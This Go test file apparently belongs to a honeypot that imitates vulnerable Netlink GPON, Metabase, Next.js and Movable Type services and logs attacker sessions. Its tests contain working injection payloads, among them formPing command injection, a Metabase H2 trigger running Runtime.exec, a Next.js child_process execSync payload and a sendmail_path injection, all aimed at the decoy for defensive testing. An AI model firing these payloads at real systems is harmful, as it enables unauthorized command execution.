package webtrap

import (
	"encoding/json"
	"net/http"
	"net/http/httptest"
	"net/url"
	"strings"
	"testing"

	"github.com/tstromberg/confuSSHion/pkg/env/netlinkgpon"
	"github.com/tstromberg/confuSSHion/pkg/env/ubuntuamd64"
	"github.com/tstromberg/confuSSHion/pkg/holodeck"
	"github.com/tstromberg/confuSSHion/pkg/store"
)

func TestNetlinkGPONEndToEnd(t *testing.T) {
	ctx := t.Context()
	st, err := store.Open(ctx, "")
	if err != nil {
		t.Fatalf("store.Open: %v", err)
	}
	defer st.Close() //nolint:errcheck // in-memory store

	gponEnv, err := netlinkgpon.New(nil, netlinkgpon.Config{})
	if err != nil {
		t.Fatalf("netlinkgpon.New: %v", err)
	}
	deck := holodeck.New(holodeck.Config{
		Store: st,
		Env:   gponEnv,
	})
	srv := NewNetlinkGPON(deck)

	// 1. Login page serves Boa header and Netlink gateway form.
	rec := httptest.NewRecorder()
	req := httptest.NewRequest(http.MethodGet, "/", http.NoBody)
	req.RemoteAddr = "198.51.100.10:51234"
	srv.ServeHTTP(rec, req)
	if rec.Code != http.StatusOK {
		t.Fatalf("GET / => %d, want 200", rec.Code)
	}
	if got := rec.Header().Get("Server"); got != boaServerHeader {
		t.Errorf("Server header = %q, want %q", got, boaServerHeader)
	}
	if !strings.Contains(rec.Body.String(), "/boaform/admin/formLogin") {
		t.Errorf("login page missing formLogin action: %q", rec.Body.String())
	}

	// 2. Admin login redirects to /admin/index.asp with session cookie.
	rec = httptest.NewRecorder()
	form := url.Values{"username": {"admin"}, "password": {"admin"}}.Encode()
	req = httptest.NewRequest(http.MethodPost, "/boaform/admin/formLogin", strings.NewReader(form))
	req.Header.Set("Content-Type", "application/x-www-form-urlencoded")
	req.RemoteAddr = "198.51.100.10:51235"
	srv.ServeHTTP(rec, req)
	if rec.Code != http.StatusFound || rec.Header().Get("Location") != "/admin/index.asp" {
		t.Fatalf("POST formLogin => %d loc=%q, want 302 /admin/index.asp", rec.Code, rec.Header().Get("Location"))
	}

	// 3. CVE-2020-8958 /boaform/admin/formPing command injection executes inside per-IP VFS.
	rec = httptest.NewRecorder()
	payload := url.Values{
		"target_addr": {"127.0.0.1; id; uname -a; echo marker-ok > /tmp/stage1.txt"},
		"waninf":      {"255"},
	}.Encode()
	req = httptest.NewRequest(http.MethodPost, "/boaform/admin/formPing", strings.NewReader(payload))
	req.Header.Set("Content-Type", "application/x-www-form-urlencoded")
	req.Header.Set("User-Agent", "Mozilla/5.0")
	req.RemoteAddr = "198.51.100.10:51236"
	srv.ServeHTTP(rec, req)
	if rec.Code != http.StatusOK {
		t.Fatalf("POST formPing => %d, want 200", rec.Code)
	}
	body := rec.Body.String()
	for _, want := range []string{"0% packet loss", "uid=0(root)", "Linux GPON-ONU 3.18.21"} {
		if !strings.Contains(body, want) {
			t.Errorf("formPing response missing %q:\n%s", want, body)
		}
	}

	// 4. Per-IP VFS persistence: same IP reads /tmp/stage1.txt; different IP cannot see it.
	rec = httptest.NewRecorder()
	readPayload := url.Values{"target_addr": {"127.0.0.1; cat /tmp/stage1.txt"}}.Encode()
	req = httptest.NewRequest(http.MethodPost, "/boaform/admin/formPing", strings.NewReader(readPayload))
	req.Header.Set("Content-Type", "application/x-www-form-urlencoded")
	req.RemoteAddr = "198.51.100.10:51237"
	srv.ServeHTTP(rec, req)
	if !strings.Contains(rec.Body.String(), "marker-ok") {
		t.Errorf("same-IP follow-up missing persisted file content:\n%s", rec.Body.String())
	}

	rec = httptest.NewRecorder()
	req = httptest.NewRequest(http.MethodPost, "/boaform/admin/formPing", strings.NewReader(readPayload))
	req.Header.Set("Content-Type", "application/x-www-form-urlencoded")
	req.RemoteAddr = "203.0.113.99:40001"
	srv.ServeHTTP(rec, req)
	if strings.Contains(rec.Body.String(), "marker-ok") {
		t.Errorf("different IP saw another IP's VFS overlay:\n%s", rec.Body.String())
	}

	// 5. Verify sessions and events were persisted to SQLite store.
	sessions, err := st.ListSessions(ctx, 20)
	if err != nil {
		t.Fatalf("ListSessions: %v", err)
	}
	foundRCE := false
	for _, s := range sessions {
		if s.AuthMethod == "http/netlink-gpon-rce" && s.Env == "netlink-gpon" {
			foundRCE = true
		}
	}
	if !foundRCE {
		t.Errorf("expected recorded http/netlink-gpon-rce session in store, got %d sessions", len(sessions))
	}

	// 6. Unknown path returns authentic Boa 404.
	rec = httptest.NewRecorder()
	req = httptest.NewRequest(http.MethodGet, "/missing.asp", http.NoBody)
	req.RemoteAddr = "198.51.100.10:51238"
	srv.ServeHTTP(rec, req)
	if rec.Code != http.StatusNotFound || !strings.Contains(rec.Body.String(), "404 Not Found") {
		t.Errorf("GET /missing.asp => %d body=%q", rec.Code, rec.Body.String())
	}
}

func TestMetabaseEndToEnd(t *testing.T) {
	ctx := t.Context()
	st, err := store.Open(ctx, "")
	if err != nil {
		t.Fatalf("store.Open: %v", err)
	}
	defer st.Close() //nolint:errcheck // in-memory store

	persona, err := ubuntuamd64.New(nil, ubuntuamd64.Config{})
	if err != nil {
		t.Fatalf("ubuntuamd64.New: %v", err)
	}
	app := persona.Metabase()
	srv := NewNetlinkGPON(holodeck.New(holodeck.Config{Store: st, Env: persona}))
	do := func(method, target, body string) *httptest.ResponseRecorder {
		t.Helper()
		rec := httptest.NewRecorder()
		req := httptest.NewRequest(method, target, strings.NewReader(body))
		req.Header.Set("Content-Type", "application/json")
		req.RemoteAddr = "198.51.100.20:40000"
		srv.ServeHTTP(rec, req)
		return rec
	}

	// The setup token leaks through the unauthenticated properties endpoint,
	// and Metabase's Jetty sends no Server header.
	rec := do(http.MethodGet, "/api/session/properties", "")
	if rec.Code != http.StatusOK || !strings.Contains(rec.Body.String(), `"setup-token":"`+app.SetupToken()+`"`) {
		t.Fatalf("properties => %d %.200q", rec.Code, rec.Body.String())
	}
	if got := rec.Header().Get("Server"); got != "" {
		t.Errorf("Server header = %q, want none", got)
	}
	// Paths the Boa decoy would claim are Metabase's single-page app here.
	if rec := do(http.MethodGet, "/boaform/admin/formLogin", ""); !strings.Contains(rec.Body.String(), "<title>Metabase</title>") {
		t.Errorf("unrouted path => %d %.200q", rec.Code, rec.Body.String())
	}

	// The H2 connection-string injection runs its command as the metabase
	// user inside the per-IP VFS.
	db := "zip:/app/metabase.jar!/sample-database.db;TRACE_LEVEL_SYSTEM_OUT=0\\;CREATE TRIGGER x BEFORE SELECT ON " +
		"INFORMATION_SCHEMA.TABLES AS $$//javascript\njava.lang.Runtime.getRuntime().exec('touch /tmp/mb-probe')\n$$--=x"
	payload, err := json.Marshal(map[string]any{
		"token":   app.SetupToken(),
		"details": map[string]any{"engine": "h2", "details": map[string]any{"db": db}},
	})
	if err != nil {
		t.Fatal(err)
	}
	if rec := do(http.MethodPost, "/api/setup/validate", string(payload)); rec.Code != http.StatusBadRequest {
		t.Errorf("validate => %d %q", rec.Code, rec.Body.String())
	}
	sessions, err := st.ListSessions(ctx, 100)
	if err != nil {
		t.Fatalf("ListSessions: %v", err)
	}
	var found bool
	for _, s := range sessions {
		found = found || s.AuthMethod == "http/metabase-validate" && s.User == app.User
	}
	if !found {
		t.Errorf("no http/metabase-validate session as %s among %d sessions", app.User, len(sessions))
	}
}

func newMultiTestServer(t *testing.T) *Server {
	t.Helper()
	st, err := store.Open(t.Context(), "")
	if err != nil {
		t.Fatalf("store.Open: %v", err)
	}
	t.Cleanup(func() { st.Close() }) //nolint:errcheck // in-memory store
	persona, err := ubuntuamd64.New(nil, ubuntuamd64.Config{})
	if err != nil {
		t.Fatalf("ubuntuamd64.New: %v", err)
	}
	return NewMulti(holodeck.New(holodeck.Config{Store: st, Env: persona}))
}

func TestNextJSRSC(t *testing.T) {
	srv := newMultiTestServer(t)
	post := func(body string) *httptest.ResponseRecorder {
		t.Helper()
		rec := httptest.NewRecorder()
		req := httptest.NewRequest(http.MethodPost, "/", strings.NewReader(body))
		req.Header.Set("Next-Action", "x")
		req.Header.Set("Content-Type", "multipart/form-data; boundary=----b")
		req.RemoteAddr = "198.51.100.30:41000"
		srv.ServeHTTP(rec, req)
		return rec
	}

	// The scanner's confirmation: the command output comes back in the
	// redirect digest and the X-Action-Redirect header.
	probe := "------b\r\nContent-Disposition: form-data; name=\"0\"\r\n\r\n" +
		`{"then":"$1:__proto__:then","_response":{"_prefix":"var res=process.mainModule.require('child_process').execSync('echo rsc-$((6*7))').toString().trim();` +
		"throw Object.assign(new Error('NEXT_REDIRECT'),{digest: `NEXT_REDIRECT;push;/login?a=${res};307;`});\"}}\r\n------b--\r\n"
	rec := post(probe)
	if rec.Code != http.StatusSeeOther || rec.Header().Get("X-Action-Redirect") != "/login?a=rsc-42;push" {
		t.Errorf("probe => %d X-Action-Redirect=%q body=%q", rec.Code, rec.Header().Get("X-Action-Redirect"), rec.Body.String())
	}
	if !strings.Contains(rec.Body.String(), `"digest":"NEXT_REDIRECT;push;/login?a=rsc-42;307;"`) {
		t.Errorf("probe body = %q", rec.Body.String())
	}
	if rec.Header().Get("X-Powered-By") != "Next.js" || rec.Header().Get("Server") != "" {
		t.Errorf("headers = %v", rec.Header())
	}

	// JSON-escaped spawn arrays run too; without a digest the error is opaque.
	rec = post(`{"_prefix":"require(\"child_process\").spawnSync(\"/bin/sh\", [\"-c\", \"touch /tmp/rsc\"])"}`)
	if rec.Code != http.StatusInternalServerError || !strings.Contains(rec.Body.String(), `1:E{"digest":"2971658870"}`) {
		t.Errorf("spawn => %d %q", rec.Code, rec.Body.String())
	}

	// Requests without Next-Action are left to other decoys.
	rec = httptest.NewRecorder()
	srv.ServeHTTP(rec, httptest.NewRequest(http.MethodPost, "/", strings.NewReader("execSync('id')")))
	if rec.Header().Get("X-Powered-By") == "Next.js" {
		t.Error("POST without Next-Action was answered as Next.js")
	}
}

func TestNodeCommand(t *testing.T) {
	tests := []struct{ src, want string }{
		{`require('child_process').execSync('id').toString()`, "id"},
		{"cp.exec(`uname -a`, cb)", "uname -a"},
		{`spawn("bash", ["-c", "echo hi"])`, "echo hi"},
		{`execFileSync('/usr/bin/touch', ['/tmp/a b'])`, "/usr/bin/touch '/tmp/a b'"},
		{`execSync(cmd)`, ""},
		{`console.log(1)`, ""},
	}
	for _, tt := range tests {
		if got := nodeCommand(unescapeJS(tt.src)); got != tt.want {
			t.Errorf("nodeCommand(%q) = %q, want %q", tt.src, got, tt.want)
		}
	}
}

func TestMovableTypeWizard(t *testing.T) {
	srv := newMultiTestServer(t)
	rec := httptest.NewRecorder()
	srv.ServeHTTP(rec, httptest.NewRequest(http.MethodGet, "/cgi-bin/mt/mt-wizard.cgi", http.NoBody))
	if rec.Code != http.StatusOK || rec.Header().Get("Server") != mtServerHeader || !strings.Contains(rec.Body.String(), `name="sendmail_path"`) {
		t.Fatalf("wizard => %d %q %.200q", rec.Code, rec.Header().Get("Server"), rec.Body.String())
	}

	form := url.Values{"__mode": {"test"}, "sendmail_path": {"/usr/sbin/sendmail;echo mt-$((6*7));"}}.Encode()
	req := httptest.NewRequest(http.MethodPost, "/mt/mt-wizard.cgi", strings.NewReader(form))
	req.Header.Set("Content-Type", "application/x-www-form-urlencoded")
	req.RemoteAddr = "198.51.100.31:41001"
	rec = httptest.NewRecorder()
	srv.ServeHTTP(rec, req)
	if body := rec.Body.String(); !strings.HasPrefix(body, "mt-42\n") || !strings.Contains(body, "Mail Configuration") {
		t.Errorf("injection => %d %.300q", rec.Code, body)
	}
}

func TestWebtrapLogsAllClientHeaders(t *testing.T) {
	ctx := t.Context()
	st, err := store.Open(ctx, "")
	if err != nil {
		t.Fatalf("store.Open: %v", err)
	}
	t.Cleanup(func() { st.Close() }) //nolint:errcheck // in-memory store

	gponEnv, err := netlinkgpon.New(nil, netlinkgpon.Config{})
	if err != nil {
		t.Fatalf("netlinkgpon.New: %v", err)
	}
	srv := NewNetlinkGPON(holodeck.New(holodeck.Config{Store: st, Env: gponEnv}))

	payload := url.Values{"target_addr": {"127.0.0.1; id"}}.Encode()
	req := httptest.NewRequest(http.MethodPost, "http://router.example/boaform/admin/formPing", strings.NewReader(payload))
	req.RemoteAddr = "198.51.100.77:55555"
	req.Header.Set("User-Agent", "ScannerBot/2.0")
	req.Header.Set("Content-Type", "application/x-www-form-urlencoded")
	req.Header.Set("X-Forwarded-For", "10.0.0.9")
	req.Header.Set("Authorization", "Basic YWRtaW46YWRtaW4=")
	req.Header.Add("X-Custom-Tag", "alpha")
	req.Header.Add("X-Custom-Tag", "beta")

	rec := httptest.NewRecorder()
	srv.ServeHTTP(rec, req)
	if rec.Code != http.StatusOK {
		t.Fatalf("POST formPing => %d, want 200", rec.Code)
	}

	sessions, err := st.ListSessions(ctx, 10)
	if err != nil {
		t.Fatalf("ListSessions: %v", err)
	}
	if len(sessions) != 1 {
		t.Fatalf("len(sessions) = %d, want 1", len(sessions))
	}
	sess, err := st.GetSession(ctx, sessions[0].SID)
	if err != nil {
		t.Fatalf("GetSession: %v", err)
	}

	// 1. The recorded http event must contain all client headers.
	var httpEvent string
	for _, ev := range sess.Events {
		if ev.Kind == "http" {
			httpEvent = ev.Output
			break
		}
	}
	for _, want := range []string{
		"Host: router.example",
		"User-Agent: ScannerBot/2.0",
		"X-Forwarded-For: 10.0.0.9",
		"Authorization: Basic YWRtaW46YWRtaW4=",
		"X-Custom-Tag: alpha",
		"X-Custom-Tag: beta",
	} {
		if !strings.Contains(httpEvent, want) {
			t.Errorf("http event missing %q:\n%s", want, httpEvent)
		}
	}

	// 2. Structured http-header rows must be linked to the session connection.
	connID, err := st.SessionConnection(ctx, sess.SID)
	if err != nil {
		t.Fatalf("SessionConnection: %v", err)
	}
	if connID == "" {
		t.Fatalf("expected non-empty connection ID for HTTP session %s", sess.SID)
	}
	reqs, err := st.ListSSHRequests(ctx, connID)
	if err != nil {
		t.Fatalf("ListSSHRequests: %v", err)
	}
	gotVals := make(map[string]bool, len(reqs))
	for _, r := range reqs {
		if r.Type != "http-header" {
			t.Errorf("unexpected request type %q (value=%q)", r.Type, r.Value)
		}
		gotVals[r.Value] = true
	}
	for _, want := range []string{
		"Host: router.example",
		"User-Agent: ScannerBot/2.0",
		"Content-Type: application/x-www-form-urlencoded",
		"X-Forwarded-For: 10.0.0.9",
		"Authorization: Basic YWRtaW46YWRtaW4=",
		"X-Custom-Tag: alpha",
		"X-Custom-Tag: beta",
	} {
		if !gotVals[want] {
			t.Errorf("recorded headers missing %q; got %+v", want, reqs)
		}
	}
}
